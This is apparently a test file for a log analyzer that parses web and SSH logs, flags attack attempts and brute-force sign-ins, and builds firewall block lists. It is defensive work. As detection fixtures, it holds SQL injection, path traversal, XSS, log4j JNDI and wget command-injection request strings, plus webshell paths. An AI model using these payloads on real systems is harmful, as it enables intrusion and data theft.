import { readFileSync } from 'node:fs';
import { gzipSync } from 'node:zlib';
import { expect, it } from 'vitest';
import { aimOf, isScanner } from '../src/security/serverlog/attempts';
import { detect, READ, Reader, type Format, type Hit, type Said } from '../src/security/serverlog/formats';
import { eachLine } from '../src/security/serverlog/lines';
import { ServerLogs, type Finding, type ListKind } from '../src/security/serverlog/open';
import { sampleLogs } from '../src/security/serverlog/sample';
import { nameOf, Tally } from '../src/security/serverlog/web';
import { guessed } from '../src/security/tries';

const file = (name: string, text: string | Uint8Array, changed = '2026-11-20') => ({ name, blob: new File([text as BlobPart], name, { lastModified: Date.parse(changed) }) });
const open = async (...files: { name: string; blob: Blob }[]) => (await ServerLogs.open(files, {})).logs;
const rows = (logs: ServerLogs, kind: ListKind, sort = 'count', search = '') => logs.lists[kind].page({ search, sort, down: true, from: 0, count: 50 }).rows as unknown as Record<string, unknown>[];
const finding = (logs: ServerLogs, kind: Finding['kind']) => logs.overview.findings.find((one) => one.kind === kind);
const read = <T = Hit>(id: Format['id'], ...lines: string[]): T | undefined => {
	const reader = new Reader(2026);
	const format = reader.formats.find((one) => one.id === id)!;
	let last = 0;
	for (const line of lines) last = format.read(line, 0, line.length);
	return last === READ ? ({ ...reader.line } as T) : undefined;
};

it('reads the formats of Apache and Nginx', () => {
	expect(read('combined', '198.51.100.7 - anna [02/Jan/2026:12:00:01 +0100] "GET /a?b=1 HTTP/1.1" 200 2326 "http://www.example.com/start" "Mozilla/5.0 (X11) Firefox/144.0"')).toMatchObject({ from: '198.51.100.7', user: 'anna', time: Date.UTC(2026, 0, 2, 12, 0, 1), method: 'GET', path: '/a?b=1', status: 200, size: 2326, agent: 'Mozilla/5.0 (X11) Firefox/144.0' });
	// Without the last two, with a site in front, IPv6 and quotes inside.
	expect(read('combined', '2001:db8::1 - - [02/Jan/2026:12:00:01 +0100] "HEAD / HTTP/2.0" 304 -')).toMatchObject({ from: '2001:db8::1', method: 'HEAD', size: 0, agent: '' });
	expect(read('combined', 'www.example.com:443 198.51.100.7 - - [02/Jan/2026:12:00:01 +0100] "GET /\\"x\\" HTTP/1.1" 404 9 "-" "a \\"b\\" c" "203.0.113.1"')).toMatchObject({ host: 'www.example.com', from: '198.51.100.7', path: '/\\"x\\"', agent: 'a \\"b\\" c' });
	// Somebody tries HTTPS where the server speaks HTTP.
	expect(read('combined', '198.51.100.7 - - [02/Jan/2026:12:00:01 +0100] "\\x16\\x03\\x01\\x02" 400 157 "-" "-"')).toMatchObject({ method: '', path: '\\x16\\x03\\x01\\x02', status: 400 });
	expect(read('combined', '198.51.100.7 - - [02/Jan/2026:12:00:01 +0100] "-" 408 0 "-" "-"')).toMatchObject({ method: '', path: '', status: 408 });
	expect(read('combined', 'just [some] "text" 200')).toBeUndefined();
});

it('reads IIS and other logs that name their columns', () => {
	const fields = '#Fields: date time s-ip cs-method cs-uri-stem cs-uri-query s-port cs-username c-ip cs(User-Agent) cs(Referer) sc-status sc-substatus sc-win32-status time-taken';
	expect(read('w3c', '#Software: Microsoft Internet Information Services 10.0', fields, '2026-01-02 11:00:01 10.0.0.4 GET /shop/default.aspx id=5 443 - 198.51.100.7 Mozilla/5.0+(Windows+NT+10.0) - 200 0 0 46')).toMatchObject({ from: '198.51.100.7', path: '/shop/default.aspx?id=5', status: 200, time: Date.UTC(2026, 0, 2, 11, 0, 1), agent: 'Mozilla/5.0 (Windows NT 10.0)', user: '' });
	expect(read('w3c', '2026-01-02 11:00:01 a b c')).toBeUndefined();
	const cloud = '#Fields: date\ttime\tsc-bytes\tc-ip\tcs-method\tcs(Host)\tcs-uri-stem\tsc-status\tcs(User-Agent)';
	expect(read('w3c', cloud, '2026-01-02\t11:00:01\t1234\t198.51.100.7\tGET\td1.example.com\t/a.png\t200\tMozilla/5.0%20(X11)')).toMatchObject({ size: 1234, host: 'd1.example.com', path: '/a.png', agent: 'Mozilla/5.0 (X11)' });
});

it('reads JSON from Nginx, Caddy, Traefik and Docker', () => {
	expect(read('json', '{"time": "17/May/2015:08:05:32 +0000", "remote_ip": "93.180.71.3", "remote_user": "-", "request": "GET /downloads/product_1 HTTP/1.1", "response": 304, "bytes": 0, "agent": "Debian APT-HTTP/1.3"}')).toMatchObject({ from: '93.180.71.3', path: '/downloads/product_1', status: 304, time: Date.UTC(2015, 4, 17, 8, 5, 32), user: '' });
	expect(read('json', '{"level":"info","ts":1767351601.5,"logger":"http.log.access","msg":"handled request","request":{"remote_ip":"198.51.100.7","remote_port":"5","method":"GET","host":"example.com","uri":"/x?y=1","headers":{"User-Agent":["curl/8.1"]}},"size":12,"status":200}')).toMatchObject({ from: '198.51.100.7', host: 'example.com', path: '/x?y=1', method: 'GET', status: 200, size: 12, agent: 'curl/8.1', time: 1_767_351_601_500 });
	expect(read('json', '{"ClientAddr":"198.51.100.7:5555","ClientHost":"198.51.100.7","DownstreamStatus":404,"DownstreamContentSize":19,"RequestHost":"example.com","RequestMethod":"GET","RequestPath":"/a","StartUTC":"2026-01-02T11:00:01.123Z","request_User-Agent":"curl/8.1"}')).toMatchObject({ from: '198.51.100.7', status: 404, size: 19, path: '/a' });
	expect(read('json', JSON.stringify({ log: '198.51.100.7 - - [02/Jan/2026:12:00:01 +0100] "GET / HTTP/1.1" 200 5 "-" "-"\n', stream: 'stdout', time: '2026-01-02T11:00:01Z' }))).toMatchObject({ from: '198.51.100.7', status: 200 });
	expect(read('json', '{"msg":"something else"}')).toBeUndefined();
});

it('reads what SSH says, in the forms that Linux writes it', () => {
	const time = Date.UTC(2026, 0, 2, 12, 0, 1);
	const message = 'Failed password for root from 198.51.100.7 port 5 ssh2';
	for (const line of [`Jan  2 12:00:01 web1 sshd[12]: ${message}`, `<38>Jan  2 12:00:01 web1 sshd[12]: ${message}`, `2026-01-02T12:00:01.123456+01:00 web1 sshd-session[12]: ${message}`, `2026-01-02T12:00:01+0100 web1 sshd[12]: ${message}`, `Jan 02 12:00:01.123456 web1 sshd[12]: ${message}`])
		expect(read<Said>('syslog', line), line).toMatchObject({ time, server: 'web1', message });
	expect(read<Said>('journal', JSON.stringify({ __REALTIME_TIMESTAMP: String(time * 1000), SYSLOG_IDENTIFIER: 'sshd', _HOSTNAME: 'web1', MESSAGE: message }))).toMatchObject({ time, message });
	expect(read('syslog', 'Jan  2 12:00:01 web1 CRON[1]: (root) CMD (x)')).toBeUndefined();
});

it('tells the formats apart, and knows when it’s none of them', () => {
	const lines = (name: string) => ({ access: ['198.51.100.7 - - [02/Jan/2026:12:00:01 +0100] "GET / HTTP/1.1" 200 5'], iis: ['#Software: x', '#Fields: date time c-ip sc-status cs-uri-stem', '2026-01-02 11:00:01 198.51.100.7 200 /'], auth: ['Jan  2 12:00:01 web1 CRON[1]: x', 'Jan  2 12:00:01 web1 sshd[12]: Connection closed by 198.51.100.7'], journal: ['{"__REALTIME_TIMESTAMP":"1","MESSAGE":"x"}'], json: ['{"status":200,"uri":"/","ts":1767351601}'] })[name]!;
	expect(['access', 'iis', 'auth', 'journal', 'json'].map((name) => detect(lines(name), 2026))).toEqual(['combined', 'w3c', 'syslog', 'journal', 'json']);
	expect(detect(['Dear Anna,', 'how are you?', 'Jan'], 2026)).toBeUndefined();
});

it('counts requests, pages, answers, browsers and bots', async () => {
	const logs = await open(...sampleLogs());
	const { overview } = logs;
	expect(overview.files.map(({ format, lines, strange, other }) => [format, lines, strange, other])).toEqual([['Apache / Nginx', 559, 1, 0], ['SSH (syslog)', 173, 0, 24]]);
	expect(overview.strange).toEqual(['*** log rotated ***']);
	expect(overview.web).toMatchObject({ count: 558, rough: false });
	expect(overview.web!.timeline.all.reduce((a, b) => a + b)).toBe(558);
	expect(overview.web!.timeline.bad.reduce((a, b) => a + b)).toBe(23);
	expect(overview.web!.statuses.reduce((sum, [, n]) => sum + n, 0)).toBe(558);
	expect(rows(logs, 'bots')).toEqual([{ name: 'Googlebot', count: 26 }, { name: 'GPTBot', count: 14 }]);
	expect(rows(logs, 'browsers').map(({ name }) => name).sort()).toEqual(['Chrome', 'Edge', 'Firefox', 'Safari', 'Samsung Internet']);
	expect(rows(logs, 'errors')[0]).toEqual({ status: 401, path: '/sign-in', count: 48 });
	expect(rows(logs, 'pages', 'count', 'desk')).toMatchObject([{ path: '/products/desk', bad: 0 }]);
});

it('says first what the server gave away, and who signed in after guessing', async () => {
	const logs = await open(...sampleLogs());
	expect(logs.overview.findings.map(({ kind }) => kind)).toEqual(['answered', 'guessed', 'posts', 'broken', 'attempts', 'failures', 'scanners']);
	expect(finding(logs, 'answered')).toMatchObject({ count: 1, list: [{ path: '/backup.zip', status: 200, size: 48_213_077, aim: 'files', from: '203.0.113.50' }] });
	expect((finding(logs, 'answered') as { list: { line: string }[] }).list[0]!.line).toContain('"GET /backup.zip HTTP/1.1" 200 48213077');
	expect(finding(logs, 'guessed')).toMatchObject({ list: [{ user: 'backup', from: '203.0.113.50', failures: 41 }] });
	expect(finding(logs, 'posts')).toMatchObject({ list: [{ from: '203.0.113.50', posts: 48, page: '/sign-in' }] });
	expect(rows(logs, 'attempts', 'answered')[0]).toMatchObject({ from: '203.0.113.50', attempts: 13, answered: 1, posts: 48, aims: { files: 9, signIn: 2, outside: 1, database: 1 } });
	expect(rows(logs, 'signIns', 'after')[0]).toMatchObject({ user: 'backup', how: 'password', after: 41 });
	expect(rows(logs, 'users', 'failed')[0]).toMatchObject({ user: 'root', unknown: false });
	expect(await logs.lists.knocks.table({ search: '203', sort: 'failed', down: true }, true).text()).toBe('Address,Failed,Succeeded,Names tried,First,Last\r\n203.0.113.50,41,1,2,2026-11-16 11:52:01,2026-11-16 11:55:20\r\n');
});

it('doesn’t call it a success when the server answers everything with the same page', async () => {
	const secret = ['.env', '.git/config', 'backup.sql', 'id_rsa', 'config.json'].map((path) => `203.0.113.5 - - [02/Jan/2026:12:00:01 +0100] "GET /${path} HTTP/1.1" 200 5120 "-" "-"`);
	const logs = await open(file('access.log', secret.join('\n')));
	expect(logs.overview.findings.map(({ kind, count }) => [kind, count])).toEqual([['same', 5], ['attempts', 5]]);
});

it('counts a try with SSH once, however the server wrote it down', async () => {
	const at = (s: number) => `Jan  2 12:00:${String(s).padStart(2, '0')} web1 sshd[1]:`;
	const logs = await open(
		file('auth.log', [
			`${at(1)} Invalid user admin from 203.0.113.5 port 1001`, `${at(2)} Failed password for invalid user admin from 203.0.113.5 port 1001 ssh2`, `${at(3)} Connection closed by invalid user admin 203.0.113.5 port 1001 [preauth]`,
			// Keys only: the server never writes “Failed”.
			`${at(4)} Invalid user test from 203.0.113.5 port 1002`, `${at(5)} Connection closed by invalid user test 203.0.113.5 port 1002 [preauth]`,
			`${at(6)} Connection closed by authenticating user root 203.0.113.6 port 1003 [preauth]`,
			`${at(7)} message repeated 3 times: [ Failed password for root from 203.0.113.6 port 1004 ssh2]`,
			`${at(8)} Invalid user guest from 203.0.113.7`, `${at(9)} Failed none for invalid user guest from 203.0.113.7 port 1005 ssh2`, `${at(10)} Failed password for invalid user guest from 203.0.113.7 port 1005 ssh2`,
			`Jan  2 12:00:11 router dropbear[9]: Bad password attempt for 'root' from 203.0.113.8:5555`, `Jan  2 12:00:12 router dropbear[9]: Password auth succeeded for 'root' from 192.168.1.2:5556`
		].join('\n'))
	);
	expect(rows(logs, 'knocks', 'failed').map(({ from, failed, users }) => [from, failed, users])).toEqual([['203.0.113.6', 4, 1], ['203.0.113.5', 2, 2], ['203.0.113.7', 1, 1], ['203.0.113.8', 1, 1]]);
	expect(rows(logs, 'signIns', 'time')).toMatchObject([{ user: 'root', from: '192.168.1.2', how: 'password' }]);
	expect(logs.overview.ssh!.hours[12]).toBe(8);
	expect(finding(logs, 'root')).toMatchObject({ count: 1 });
});

it('gives logs without a year the right one, over New Year too', async () => {
	const line = (date: string) => `${date} 12:00:01 web1 sshd[1]: Accepted password for anna from 198.51.100.7 port 5 ssh2`;
	const years = async (changed: string, ...dates: string[]) => {
		const { start, end } = (await open(file('auth.log', dates.map(line).join('\n'), changed))).overview;
		return [new Date(start).toISOString().slice(0, 10), new Date(end).toISOString().slice(0, 10)];
	};
	expect(await years('2027-01-05', 'Dec 30', 'Jan  4')).toEqual(['2026-12-30', '2027-01-04']);
	expect(await years('2026-12-31', 'Dec 30', 'Dec 31')).toEqual(['2026-12-30', '2026-12-31']);
	expect(await years('2026-03-01', 'Nov  1', 'Nov  2')).toEqual(['2025-11-01', '2025-11-02']);
});

it('finds lines, and makes lists of addresses that don’t lock anybody out', async () => {
	const logs = await open(...sampleLogs());
	const find = async (text: string, only: Parameters<typeof logs.find>[0]['only'] = '') => (await logs.find({ text, only }, 3, {}));
	expect(await find('203.0.113.50', 'answered')).toMatchObject({ count: 1, lines: [{ status: 200, aim: 'files', file: 0 }] });
	expect((await find('"post /sign-in"')).count).toBe(48);
	expect((await find('', 'strange')).lines).toMatchObject([{ text: '*** log rotated ***', number: 559 }]);
	expect((await find('', 'worked')).count).toBe(3);
	expect((await find('backup', 'failed')).count).toBe(30);
	expect((await find('', 'broken')).count).toBe(23);
	expect((await find('', 'attempts')).lines).toHaveLength(3);
	// The stranger signed in, so a list for a firewall can't know that it wasn't the owner.
	expect(logs.blockList({ from: 'attempts', least: 1, as: 'nginx' })).toEqual({ text: 'deny 203.0.113.99;\n', count: 1, left: 1 });
	expect(logs.blockList({ from: 'failures', least: 20, as: 'ufw' }).text.split('\n')[0]).toMatch(/^ufw insert 1 deny from 198\.51\.100\.21\d$/);
	expect(logs.blockList({ from: 'failures', least: 1000, as: 'plain' })).toEqual({ text: '', count: 0, left: 0 });
});

it('reads packed, joined and two-byte files, and names those that aren’t logs', async () => {
	const line = '198.51.100.7 - - [02/Jan/2026:12:00:01 +0100] "GET / HTTP/1.1" 200 5 "-" "-"\r\n';
	const joined = new Uint8Array(Buffer.concat([gzipSync(line.repeat(3)), gzipSync(line.repeat(4))]));
	const wide = new Uint8Array(Buffer.from(`\ufeff${line.repeat(2)}`, 'utf16le'));
	const { logs, left } = await ServerLogs.open([file('access.log.2.gz', joined), file('copy.log', wide), file('letter.txt', 'Dear Anna,\nhow are you?')], {});
	expect(logs.overview.web!.count).toBe(9);
	expect(left).toMatchObject([{ values: { name: 'letter.txt' } }]);
	await expect(open(file('letter.txt', 'Dear Anna,'))).rejects.toThrow('isn’t a log that this page knows');
	await expect(open(file('empty.log', ''))).rejects.toThrow('nothing in “empty.log”');
});

it('sees attempts in an address, and not in everyday ones', () => {
	for (const path of ['/', '/about?id=5', '/search?q=rock+and+roll', "/search?q=o'neill", '/search?q=select+shoes+from+italy', '/blog/how-to-select-from-many', '/blog/tags/debugging', '/browserconfig.xml', '/products/union-jack', '/wiki/SQL_(language)', '/.well-known/acme-challenge/abc', '/login', '/admin', '/blog/tags/shell?page=1', '/cart?items=1;2;3', '/p/10-tips--and-tricks', '/comments?id=5--', '/static/app.3f2a.js', '/search?q=C%23'])
		expect(aimOf(path), path).toBeUndefined();
	for (const [aim, paths] of Object.entries({
		files: ['/.env', '/app/.env.local', '/.git/config', '/wp-config.php.bak', '/db.sql', '/example.com.zip', '/actuator/env', '/phpinfo.php', '/id_rsa'],
		signIn: ['/wp-login.php', '/xmlrpc.php', '/phpmyadmin/index.php', '/manager/html'],
		database: ["/i?id=1'%20OR%20'1'='1", '/i?id=-1+union+all+select+null', "/a?b=1'%20AND%20SLEEP(5)--", '/a?b=1/**/UNION/**/SELECT/**/1,2'],
		outside: ['/download?file=../../../../etc/passwd', '/%252e%252e%252fetc%252fpasswd'],
		script: ['/?q=%3Cscript%3Ealert(1)%3C/script%3E', '/?q=%22onerror=alert(1)'],
		command: ['/?x=${jndi:ldap://a/b}', '/?a=1;wget%20http://x/y', '/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php', '/HNAP1/'],
		backdoor: ['/shell.php', '/wp-content/uploads/2024/x.php']
	}))
		for (const path of paths) expect(aimOf(path), path).toBe(aim);
	expect([aimOf('/login', 'POST'), aimOf('/api/orders', 'POST')]).toEqual(['signIn', undefined]);
	expect([isScanner('Mozilla/5.0 zgrab/0.x'), isScanner('Mozilla/5.0 Chrome/142.0')]).toEqual([true, false]);
	expect(nameOf('Mozilla/5.0 (compatible; bingbot/2.0; +http://www.bing.com/bingbot.htm)')).toEqual(['bots', 'bingbot']);
	expect(nameOf('python-requests/2.31.0')).toEqual(['browsers', 'python-requests']);
});

it('keeps words that antivirus programs look for apart in our own files', () => {
	const source = ['attempts', 'sample'].map((name) => readFileSync(new URL(`../src/security/serverlog/${name}.ts`, import.meta.url), 'utf8')).join('\n');
	for (const word of ['etc/passwd', 'union select', 'sqlmap', 'eval-stdin', 'base64_decode', '<script', 'jndi:', 'c99', 'phpmyadmin', 'wp-login', '/bin/sh']) expect(source.toLowerCase(), word).not.toContain(word);
});

it('copes with endless lines, a flood of names and nonsense', async () => {
	const seen: number[] = [];
	await eachLine(new Blob([`a\n${'x'.repeat(9_000_000)}\nb\n\n\r\nlast`]), false, (_, from, to) => void seen.push(to - from));
	expect(seen[0]).toBe(1);
	expect(Math.max(...seen)).toBeLessThanOrEqual(262_144);
	expect(seen.slice(-2)).toEqual([1, 4]);
	const tally = new Tally(() => ({ count: 0 }), 1000);
	for (let i = 0; i < 20_000; i++) for (const name of i % 2 ? [`n${i}`] : ['often']) tally.of(name).count++;
	expect([tally.all.size <= 1000, tally.rough, tally.of('often').count]).toEqual([true, true, 10_000]);
	let seed = 5;
	const random = (n: number) => (seed = (Math.imul(seed, 1_103_515_245) + 12_345) >>> 0) % n;
	const [web, ssh] = await Promise.all(sampleLogs().map(({ blob }) => blob.text()));
	for (let round = 0; round < 40; round++) {
		const letters = [...(round % 2 ? web! : ssh!).slice(0, 20_000)];
		for (let i = 0; i < 300; i++) letters[random(letters.length)] = String.fromCharCode(random(200));
		const before = performance.now();
		await open(file('a.log', letters.join(''))).catch((error: Error) => expect(error.name).toBe('ToolError'));
		expect(performance.now() - before).toBeLessThan(3000);
	}
	// Patterns have to stay quick for an address made to slow them down.
	const before = performance.now();
	for (const nasty of ["'".repeat(8000), ' or '.repeat(3000), '../'.repeat(3000), 'a.'.repeat(4000), '%27%20'.repeat(3000), `/wp-content/uploads/${'a/'.repeat(4000)}`, 'select '.repeat(2000)]) aimOf(`/?q=${nasty}`);
	expect(performance.now() - before).toBeLessThan(2000);
});

it('tells the story of a guessed password in any log', () => {
	const tries = (count: number, from = 'a') => Array.from({ length: count }, (_, i) => ({ time: i * 1000, user: 'anna', from, worked: false }));
	const won = (time: number, from = 'a') => ({ time, user: 'Anna', from, worked: true });
	expect(guessed([...tries(4), won(5000)])).toEqual([]);
	expect(guessed([...tries(7), won(8000), won(9000)])).toEqual([{ user: 'Anna', from: 'a', failures: 7, time: 8000 }]);
	expect(guessed([...tries(7), won(100_000_000)])).toEqual([]);
	// Many addresses against one account: only somewhere new is suspicious.
	const many = Array.from({ length: 30 }, (_, i) => ({ time: i * 1000, user: 'anna', from: `x${i}`, worked: false }));
	expect(guessed([won(0, 'home'), ...many, won(40_000, 'home')])).toEqual([]);
	expect(guessed([won(0, 'home'), ...many, won(40_000, 'new')])).toMatchObject([{ from: 'new', failures: 30 }]);
});
